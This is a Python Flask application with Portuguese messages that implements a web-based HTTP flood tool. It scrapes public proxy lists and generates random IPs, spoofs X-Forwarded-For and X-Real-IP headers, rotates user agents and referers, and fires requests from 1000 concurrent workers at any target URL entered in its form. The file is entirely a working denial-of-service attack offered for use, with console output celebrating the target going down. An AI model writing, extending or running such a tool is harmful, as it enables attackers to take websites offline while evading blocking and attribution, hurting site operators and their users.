from flask import Flask, render_template, request, jsonify
import asyncio
import aiohttp
import random
import re
import itertools
import string
import time
import webbrowser
import threading

app = Flask(__name__)

user_agents = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/90.0.4430.93 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.0 Safari/605.1.15",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:89.0) Gecko/20100101 Firefox/89.0",
    "Mozilla/5.0 (Linux; Android 11; SM-G981B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/90.0.4430.210 Mobile Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 14_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.0 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Windows NT 6.1; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/47.0.2526.111 Safari/537.36",
    "Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:65.0) Gecko/20100101 Firefox/65.0",
    "Mozilla/5.0 (iPad; CPU OS 13_3 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) CriOS/80.0.3987.95 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 10; Pixel 3 XL) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.106 Mobile Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_14_6) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.121 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/95.0.4638.69 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 11_2_3) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/89.0.4389.90 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/100.0.4896.127 Safari/537.36",
    "Mozilla/5.0 (Linux; Android 12; SM-G998B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/98.0.4758.102 Mobile Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.114 Safari/537.36"
]

proxy_sources = [
    "https://www.us-proxy.org",
    "https://www.socks-proxy.net",
    "https://proxyscrape.com/free-proxy-list",
    "https://www.proxynova.com/proxy-server-list/",
    "https://proxybros.com/free-proxy-list/",
    "https://proxydb.net/",
    "https://spys.one/en/free-proxy-list/",
    "https://www.freeproxy.world/?type=&anonymity=&country=&speed=&port=&page=1",
    "https://hasdata.com/free-proxy-list",
    "https://www.proxyrack.com/free-proxy-list/",
    "https://api.proxyscrape.com/v2/?request=displayproxies&protocol=http&timeout=10000&country=all&ssl=all&anonymity=all",
    "https://raw.githubusercontent.com/proxifly/free-proxy-list/main/proxies/all/data.txt",
    "https://raw.githubusercontent.com/clarketm/proxy-list/master/proxy-list-raw.txt",
    "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt",
    "https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/proxy.txt",
    "https://raw.githubusercontent.com/hookzof/socks5_list/master/proxy.txt",
    "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/http.txt",
    "https://raw.githubusercontent.com/jetkai/proxy-list/main/online-proxies/txt/proxies.txt",
    "https://www.proxy-list.download/api/v1/get?type=http",
    "https://www.proxy-list.download/api/v1/get?type=socks4",
    "https://www.proxy-list.download/api/v1/get?type=socks5",
    "https://raw.githubusercontent.com/mmpx12/proxy-list/master/proxies.txt",
    "https://raw.githubusercontent.com/hendrikbgr/Free-Proxy-List/main/proxies.txt"
]

async def fetch_ip_addresses(url):
    connector = aiohttp.TCPConnector(ssl=False)
    async with aiohttp.ClientSession(connector=connector) as session:
        try:
            async with session.get(url, timeout=5) as response:
                text = await response.text()
                ip_addresses = re.findall(r"\b(?:[0-9]{1,3}\.){3}[0-9]{1,3}\b", text)
                return ip_addresses
        except Exception as e:
            print(f"Falha ao buscar IPs de {url}: {e}")
            return []

async def get_all_ips():
    tasks = [fetch_ip_addresses(url) for url in proxy_sources]
    ip_lists = await asyncio.gather(*tasks, return_exceptions=True)
    all_ips = [ip for sublist in ip_lists if isinstance(sublist, list) for ip in sublist]
    all_ips.extend([f"{random.randint(1, 255)}.{random.randint(0, 255)}.{random.randint(0, 255)}.{random.randint(0, 255)}" for _ in range(2000)])  # Aumentar o número de IPs aleatórios
    return all_ips

async def send_request(session, ip_address, target_url):
    headers = {
        "User-Agent": random.choice(user_agents),
        "X-Forwarded-For": ip_address,
        "Accept": random.choice(["text/html", "application/json", "text/plain", "*/*"]),
        "Accept-Language": random.choice(["en-US", "pl-PL", "de-DE", "fr-FR", "es-ES", "it-IT"]),
        "Accept-Encoding": random.choice(["gzip", "deflate", "br"]),
        "Cache-Control": "no-cache",
        "Connection": random.choice(["keep-alive", "close"]),
        "X-Real-IP": ip_address,
        "X-Request-ID": ''.join(random.choices(string.ascii_letters + string.digits, k=32)),
        "Referer": random.choice(["https://google.com", "https://bing.com", "https://yahoo.com", target_url, "https://duckduckgo.com"]),
        "Origin": random.choice(["https://example.com", target_url, "https://randomsite.com"])
    }
    try:
        async with session.get(target_url, headers=headers, timeout=2) as response:
            return response.status
    except Exception:
        return None

async def attack_worker(session, ip_cycle, requests_per_worker, target_url):
    for _ in range(requests_per_worker):
        ip_address = next(ip_cycle)
        status = await send_request(session, ip_address, target_url)
        print(f"fsociety@root -> {target_url} with IP: {ip_address} - Status: {status}")

async def attack(target_url, num_requests):
    ip_list = await get_all_ips()
    if not ip_list:
        print("Nenhuma lista de IP encontrada. Gerando IPs aleatórios...")
        ip_list = [f"10.0.{random.randint(0, 255)}.{random.randint(0, 255)}" for _ in range(3000)]  # Aumentar o número de IPs aleatórios
    ip_cycle = itertools.cycle(ip_list)
    requests_per_worker = num_requests // 1000

    async def worker():
        connector = aiohttp.TCPConnector(ssl=False)
        async with aiohttp.ClientSession(connector=connector) as session:
            await attack_worker(session, ip_cycle, requests_per_worker, target_url)

    start_time = time.time()
    tasks = [worker() for _ in range(1000)]
    await asyncio.gather(*tasks, return_exceptions=True)
    elapsed_time = time.time() - start_time
    print(f"Ataque terminado em {elapsed_time:.2f} segundos. Alvo para baixo!")

@app.route('/')
def index():
    return render_template('index.html')

@app.route('/attack', methods=['POST'])
def attack_route():
    data = request.json
    target_url = data.get('target_url')
    num_requests = data.get('num_requests')

    if not target_url or num_requests is None:
        return jsonify({"error": "URL de destino e número de requisições são obrigatórios"}), 400

    try:
        num_requests = int(num_requests)
    except ValueError:
        return jsonify({"error": "O número de requisições deve ser um número inteiro"}), 400

    asyncio.run(attack(target_url, num_requests))
    return jsonify({"message": "Ataque iniciado"})

def open_browser():
    webbrowser.open('http://127.0.0.1:5000/')

if __name__ == '__main__':
    threading.Timer(1.25, open_browser).start()
    app.run(debug=True)